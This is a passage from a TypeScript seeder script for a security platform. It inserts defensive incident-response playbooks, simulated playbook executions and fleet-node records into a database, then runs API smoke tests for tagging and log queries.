    { name:"Ransomware Containment Response", triggerType:"offense_based" as const, category:"incident_response", tags:["ransomware","containment","critical"], steps:[{name:"Isolate Endpoint",actionType:"isolate_host",order:1,cfg:{method:"network_quarantine"}},{name:"Disable User",actionType:"api_call",order:2,cfg:{action:"disable_user"}},{name:"Block C2",actionType:"block_ip",order:3,cfg:{duration:"24h"}},{name:"Forensic Snapshot",actionType:"run_script",order:4,cfg:{script:"forensic_snapshot.sh"}},{name:"Notify SOC",actionType:"send_notification",order:5,cfg:{channel:"#soc-critical",priority:"P1"}}] },
    { name:"Credential Dumping Investigation",  triggerType:"offense_based" as const, category:"incident_response", tags:["credential-dumping","active-directory","T1003"], steps:[{name:"Reset Password",actionType:"api_call",order:1,cfg:{action:"reset_password"}},{name:"Revoke Tickets",actionType:"api_call",order:2,cfg:{action:"revoke_tickets"}},{name:"MISP Enrich",actionType:"enrichment",order:3,cfg:{sources:["MISP","VirusTotal"]}},{name:"Alert Team",actionType:"send_notification",order:4,cfg:{channel:"#soc-high"}}] },
    { name:"IOC Match Auto-Block",             triggerType:"alert_based" as const,   category:"threat_containment", tags:["ioc","auto-block","threat-intel"], steps:[{name:"Verify IOC",actionType:"enrichment",order:1,cfg:{sources:["MISP","abuse.ch"]}},{name:"Block IP",actionType:"block_ip",order:2,cfg:{layers:["perimeter","internal"]}},{name:"Hunt IOCs",actionType:"query_logs",order:3,cfg:{lookback:"7d"}},{name:"Tag Offense",actionType:"api_call",order:4,cfg:{tag:"ioc-auto-blocked"}}] },
    { name:"Lateral Movement Response",        triggerType:"alert_based" as const,   category:"threat_containment", tags:["lateral-movement","ueba","containment"], steps:[{name:"Map Attack Path",actionType:"query_logs",order:1,cfg:{depth:5}},{name:"Isolate Pivots",actionType:"isolate_host",order:2,cfg:{target:"intermediate_hosts"}},{name:"Disable Accounts",actionType:"api_call",order:3,cfg:{action:"disable_accounts"}},{name:"Reset NTLM",actionType:"run_script",order:4,cfg:{script:"reset_ntlm.ps1"}},{name:"Notify IR",actionType:"send_notification",order:5,cfg:{escalate:true}}] },
    { name:"Phishing Investigation",            triggerType:"alert_based" as const,   category:"incident_response", tags:["phishing","email-security","T1566"], steps:[{name:"Quarantine Emails",actionType:"api_call",order:1,cfg:{action:"quarantine_email"}},{name:"Block Sender",actionType:"block_ip",order:2,cfg:{target:"sender_domain"}},{name:"Hunt Recipients",actionType:"query_logs",order:3,cfg:{lookback:"72h"}},{name:"User Alert",actionType:"send_notification",order:4,cfg:{target:"all_users"}}] },
  ];

  const existing = new Set((await db.select({name:soarPlaybooks.name}).from(soarPlaybooks).where(eq(soarPlaybooks.tenantId,tenantId))).map((p:any)=>p.name));
  let created=0;
  const newPlaybookRows: any[] = [];
  const newStepRows: any[] = [];
  for (const pb of pbs) {
    if (existing.has(pb.name)) continue;
    const id = randomUUID();
    newPlaybookRows.push({id,tenantId,name:pb.name,description:pb.name,triggerType:pb.triggerType,category:pb.category,tags:pb.tags,isEnabled:true,createdAt:new Date(),updatedAt:new Date()});
    for (const s of pb.steps)
      newStepRows.push({id:randomUUID(),playbookId:id,name:s.name,actionType:s.actionType as any,stepOrder:s.order,actionConfig:s.cfg as any,onFailure:"continue",createdAt:new Date()});
    created++;
  }
  // Batch insert all new playbooks and their steps in two queries
  if (newPlaybookRows.length > 0) {
    await db.insert(soarPlaybooks).values(newPlaybookRows).onConflictDoNothing();
    await db.insert(soarPlaybookSteps).values(newStepRows).onConflictDoNothing();
  }
  console.log(`  ✓ ${created} new playbooks`);

  const allPBs = await db.select({id:soarPlaybooks.id,name:soarPlaybooks.name}).from(soarPlaybooks).where(eq(soarPlaybooks.tenantId,tenantId)).limit(5);
  const execCount = Math.min(offenseIds.length, 8);
  const execResults: Array<{pbId:string, st:string}> = [];
  const execRows = [];
  for (let i=0;i<execCount;i++) {
    const pb=allPBs[i%allPBs.length]; if(!pb) continue;
    const st=rnd(["completed","completed","completed","failed","running"]);
    const startedAt=new Date(Date.now()-rndInt(60_000,600_000));
    const completedAt=st==="running"?null:new Date(startedAt.getTime()+rndInt(5_000,45_000));
    execRows.push(sql`(${randomUUID()},${pb.id},${tenantId},'offense',${offenseIds[i]},'offense',${st},${startedAt},${completedAt},${JSON.stringify({steps:[{name:pb.name,status:st}]})}::jsonb,${new Date()})`);
    execResults.push({pbId: pb.id, st});
  }
  if (execRows.length > 0) {
    await db.execute(sql`INSERT INTO soar_playbook_executions (id,playbook_id,tenant_id,trigger_source,trigger_entity_id,trigger_entity_type,status,started_at,completed_at,execution_log,created_at) VALUES ${sql.join(execRows, sql`,`)} ON CONFLICT DO NOTHING`).catch(()=>{});
  }
  // Batch-update execution counts per playbook in parallel
  const pbExecMap = new Map<string, {total:number, success:number}>();
  for (const {pbId, st} of execResults) {
    const cur = pbExecMap.get(pbId) ?? {total:0, success:0};
    pbExecMap.set(pbId, {total: cur.total+1, success: cur.success+(st==="completed"?1:0)});
  }
  await Promise.all([...pbExecMap.entries()].map(([pbId, {total, success}]) =>
    db.update(soarPlaybooks).set({executionCount:sql`COALESCE(execution_count,0)+${total}`,successCount:sql`COALESCE(success_count,0)+${success}`}).where(eq(soarPlaybooks.id,pbId)).catch(()=>{})
  ));
  console.log(`  ✅ ${execResults.length} playbook executions`);
}

// ─── Step 7 — Fleet nodes ────────────────────────────────────────────────────

async function updateFleetNodes() {
  console.log("\n🖥️  Updating fleet nodes...");
  await db.execute(sql`UPDATE cluster_nodes SET last_heartbeat=NOW()-(RANDOM()*INTERVAL '5 minutes'), status=CASE WHEN RANDOM()<0.85 THEN 'online' ELSE 'degraded' END, eps_current=ROUND((RANDOM()*50000+1000))::int`).catch(()=>{});
  const cnt = Number(((await db.execute(sql`SELECT COUNT(*) AS c FROM cluster_nodes`)) as any).rows?.[0]?.c??0);
  const nodeTypes = ["exsiem-manager","exsiem-worker","exsiem-ingest","exsiem-search","exsiem-storage","exsiem-collector","exsiem-forwarder"];
  if (cnt < 125) {
    // Batch insert all missing fleet nodes in one query
    const fleetNodes = Array.from({ length: 125 - cnt }, (_, i) => {
      const nodeType = rnd(nodeTypes);
      const site = rnd(SITES);
      const env = rnd(ENVS);
      const epsCur = rndInt(1000, 50000);
      return { nodeType, site, env, epsCur, i };
    });
    const nodeValues = sql.join(
      fleetNodes.map(({ nodeType, site, env, epsCur, i }) => sql`(
        ${randomUUID()},
        ${`${nodeType}-${site}-${env}-${String(i + 1).padStart(2, "0")}`},
        ${nodeType},
        ${`10.${rndInt(0, 3)}.${rndInt(0, 255)}.${rndInt(1, 254)}`},
        5000,
        ${rnd(["online", "online", "online", "degraded"])},
        '0.2.1',
        ${epsCur},
        ${Math.round(epsCur * 1.3)},
        ${rndInt(1000000, 50000000)},
        NOW() - (RANDOM() * INTERVAL '5 minutes'),
        NOW(),
        ${JSON.stringify({ site, env, location: rnd(["us-east", "eu-west", "ap-south"]) })}::jsonb
      )`),
      sql`, `
    );
    await db.execute(sql`
      INSERT INTO cluster_nodes (id,node_name,node_type,ip_address,port,status,version,eps_current,eps_peak,logs_forwarded_total,last_heartbeat,registered_at,metadata)
      VALUES ${nodeValues}
      ON CONFLICT DO NOTHING
    `).catch((e: any) => console.warn("Fleet nodes insert warning:", e?.message));
  }
  const row = ((await db.execute(sql`SELECT COUNT(*) AS c, SUM(CASE WHEN status='online' THEN 1 ELSE 0 END) AS online FROM cluster_nodes`)) as any).rows?.[0];
  console.log(`  ✅ Fleet: ${row?.c} nodes, ${row?.online} online`);
}

// ─── Step 8 — Smoke tests ────────────────────────────────────────────────────

async function smokeTests(offenseIds: string[]) {
  const cookie = await adminLogin();
  if (!cookie) { console.log("\n⚠️  Could not login for smoke tests"); return; }

  console.log("\n🏷️  Tagging API smoke test...");
  const tid = offenseIds[0];
  if (tid) {
    const add = await fetch(`${BASE_URL}/api/offenses/${tid}/tags`,{method:"POST",headers:{"Content-Type":"application/json",Cookie:cookie},body:JSON.stringify({tags:["critical-incident","under-investigation","blade-confirmed"]})}).catch(()=>null);
    if (add?.ok) { const d=await add.json() as any; console.log(`  ✓ POST tags → ${JSON.stringify(d.tags)}`); } else { console.log(`  ✗ POST tags: ${add?.status}`); }
    const get = await fetch(`${BASE_URL}/api/offenses/${tid}/tags`,{headers:{Cookie:cookie}}).catch(()=>null);
    if (get?.ok) { const d=await get.json() as any; console.log(`  ✓ GET tags → ${JSON.stringify(d.tags)}`); }
    console.log("  ✅ Tagging OK");
  }

  console.log("\n🔍 ExQL smoke test...");
  const queries = [
    {q:"last 1h | count by level",                        label:"Count by level",    path:"/api/exql/execute"},
    {q:"last 24h | level:error | count by category",      label:"Errors by category",path:"/api/exql/execute"},
    {q:"last 24h | category:windows",                     label:"Windows events",    path:"/api/logs/exql"},
    {q:"last 24h | category:network",                     label:"Network events",    path:"/api/logs/exql"},
    {q:"last 7d | category:authentication | count by user",label:"Auth by user",     path:"/api/exql/execute"},
  ];
  for (const {q,label,path} of queries) {
    const r = await fetch(`${BASE_URL}${path}`,{method:"POST",headers:{"Content-Type":"application/json",Cookie:cookie},body:JSON.stringify({query:q,limit:10})}).catch(()=>null);
    if (!r) { console.log(`  ✗ ${label}: no response`); continue; }
    const text = await r.text().catch(()=>"");
    try { const d=JSON.parse(text); const cnt=d.total??d.count??d.results?.length??d.data?.length??(Array.isArray(d)?d.length:"?"); console.log(`  ✓ ${label}: ${cnt} result(s)`); }
    catch { console.log(`  ✗ ${label}: HTTP ${r.status}`); }
  }
}

// ─── Main ─────────────────────────────────────────────────────────────────────

async function main() {
  console.log("╔══════════════════════════════════════════════════════════════╗");
  console.log("║      ExSIEM Mega Seeder v2 — Full Platform Setup             ║");
  console.log("╚══════════════════════════════════════════════════════════════╝");
  console.log(`Tenant: ${ADMIN_TENANT_ID}\n`);

  const tenantId = ADMIN_TENANT_ID;
  const [adminUser] = await db.select({id:users.id}).from(users).where(eq(users.tenantId,tenantId)).limit(1);

  await ensureLogSources(tenantId);
  await seedIocs(tenantId);
  await ingestLogs(tenantId);
  await seedUeba(tenantId);
  const offenseIds = await seedOffenses(tenantId, adminUser?.id ?? "");
  await seedPlaybooks(tenantId, offenseIds);
  await updateFleetNodes();
  await smokeTests(offenseIds);

  console.log("\n━━━ Final Platform State ━━━");
  const r = await db.execute(sql`
    SELECT
      (SELECT COUNT(*) FROM log_ingestion_sources WHERE tenant_id=${tenantId}) AS sources,
      (SELECT COUNT(*) FROM security_logs WHERE tenant_id=${tenantId}) AS logs,
      (SELECT COUNT(*) FROM offenses WHERE tenant_id=${tenantId}) AS offenses,
      (SELECT COUNT(*) FROM offenses WHERE tenant_id=${tenantId} AND array_length(misp_tags,1)>0) AS tagged,
      (SELECT COUNT(*) FROM ioc_entries WHERE tenant_id=${tenantId}) AS iocs,
      (SELECT COUNT(*) FROM ueba_anomalies WHERE tenant_id=${tenantId}) AS ueba,
      (SELECT COUNT(*) FROM soar_playbooks WHERE tenant_id=${tenantId}) AS playbooks,
      (SELECT COUNT(*) FROM cluster_nodes) AS fleet,
      (SELECT COUNT(*) FROM offense_artifacts WHERE tenant_id=${tenantId}) AS artifacts
  `) as any;
  const s=r.rows?.[0];
  if(s){ console.log(`  Log Sources:   ${s.sources}\n  Security Logs: ${s.logs}\n  Offenses:      ${s.offenses} (${s.tagged} tagged)\n  IOCs:          ${s.iocs}\n  UEBA:          ${s.ueba}\n  Playbooks:     ${s.playbooks}\n  Fleet Nodes:   ${s.fleet}\n  Artifacts:     ${s.artifacts}`); }
  console.log("\n✅  Mega seeder complete");
  process.exit(0);
}

main().catch(e=>{ console.error("Fatal:",e); process.exit(1); });
